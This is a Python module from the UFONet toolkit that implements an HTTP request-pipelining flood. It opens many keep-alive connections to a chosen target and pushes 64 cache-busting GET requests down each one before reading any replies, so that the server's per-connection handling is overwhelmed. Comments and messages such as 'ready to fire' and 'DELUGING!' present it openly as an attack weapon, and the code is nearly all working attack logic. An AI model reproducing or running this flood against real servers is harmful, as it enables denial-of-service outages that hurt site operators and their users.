#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._http_attack import (
    AttackError,
    MAX_CONCURRENCY,
    MAX_DURATION,
    AttackStats,
    SocketRegistry,
    bounded_int,
    close_socket,
    effective_concurrency,
    load_user_agents,
    make_tls_context,
    parse_target,
    resolve_target,
)
import random
import socket
import ssl
import threading
import time

# UFONet HTTP Request Pipelining Flood (PIPELINE)
# HTTP/1.1 keep-alive lets a client send request after request on one socket
# without waiting for any reply. Pipelining N requests per connection turns
# the target's per-connection accounting into the bottleneck while the client
# pays almost nothing.
#
# The historical count-based weapon.  It keeps its original
# "rounds = number of links" semantics and still returns as soon as the links
# are engaged, but the implementation was rewritten because the old one:
#   * spawned one unbounded daemon thread per link that was never joined,
#   * drained the replies with an endless 'while True' loop,
#   * never verified TLS (it forced CERT_NONE),
#   * had no private/special-target guard.
#
# The new version bounds every link, closes every socket it owns, verifies
# TLS by default and refuses private/special targets unless the operator
# explicitly opts in.

BATCH = 64 # requests pipelined per keep-alive connection


def pipelined(ip, port, batch=BATCH, strict_tls=True, socket_registry=None, stats=None,
              max_seconds=MAX_DURATION, server_name=None):
    """One keep-alive connection, `batch` requests written before any read."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    sent = 0
    try:
        sock.connect((ip, port))
        if socket_registry is not None:
            socket_registry.register(sock)
        if port == 443:
            ctx = make_tls_context(strict_tls)
            sock = ctx.wrap_socket(sock, server_hostname=server_name or ip)
        user_agent = random.choice(load_user_agents()).strip()
        host = str(server_name or ip)
        for _ in range(batch):
            cache_buster = "%08x" % random.getrandbits(32)
            req = ("GET /?cb=" + cache_buster + " HTTP/1.1\r\nHost: " + host +
                   "\r\nUser-Agent: " + user_agent +
                   "\r\nCache-Control: no-cache\r\nConnection: keep-alive\r\n\r\n")
            sock.sendall(req.encode())
            sent += 1
        if stats is not None:
            stats.increment("requests", sent)
        deadline = time.monotonic() + max(1.0, float(max_seconds))
        while time.monotonic() < deadline:
            data = sock.recv(65536)  # drain the replies so the socket stays usable
            if not data:
                break
    except (OSError, socket.error, ssl.SSLError):
        pass
    finally:
        if socket_registry is not None:
            socket_registry.unregister(sock)
        close_socket(sock)
    return sent


class PIPELINE(object):
    def __init__(self, strict_tls=True, allow_private=False, max_seconds=MAX_DURATION):
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)
        self.max_seconds = max(1.0, min(float(max_seconds), float(MAX_DURATION)))
        self.socket_registry = SocketRegistry()
        self.stats = AttackStats()

    def attacking(self, target, rounds):
        print("[Info] [AI] HTTP Request Pipelining Flood (PIPELINE) is ready to fire: [" , rounds, "links ]")
        try:
            parsed = parse_target(target)
            resolved = resolve_target(
                parsed,
                allow_private=getattr(self, 'allow_private', False),
            )
        except AttackError as exc:
            print("[Error] [AI] [PIPELINE] Invalid target -> [" + str(exc) + "]")
            return
        host = resolved.target.host
        port = resolved.target.port
        address = resolved.addresses[0][3]
        total = max(1, int(rounds))
        concurrency = effective_concurrency(
            bounded_int(total, 'rounds', 1, MAX_CONCURRENCY))
        stop_event = threading.Event()
        socket_registry = self.socket_registry
        stats = self.stats
        threads = []
        for index in range(total):
            thread = threading.Thread(
                target=self._link,
                args=(address, port, stop_event, socket_registry, stats, host),
                daemon=True)
            thread.start()
            threads.append(thread)
            print("[Info] [AI] [PIPELINE] Pipelining batch on link ["+str(index+1)+"] -> [DELUGING!]")
            time.sleep(0.05)
        supervisor = threading.Thread(
            target=self._supervise,
            args=(threads,),
            daemon=True)
        supervisor.start()

    def _supervise(self, threads):
        """Wait for the links and release every socket they own."""
        for thread in threads:
            thread.join(timeout=self.max_seconds)
        self.socket_registry.close_all()
        print("[Info] [AI] [PIPELINE] Complete: requests=" + str(self.stats.get("requests")))

    def _link(self, ip, port, stop_event, socket_registry, stats, server_name):
        try:
            pipelined(
                ip,
                port,
                strict_tls=getattr(self, 'strict_tls', True),
                socket_registry=socket_registry,
                stats=stats,
                max_seconds=self.max_seconds,
                server_name=server_name,
            )
        except Exception:
            pass
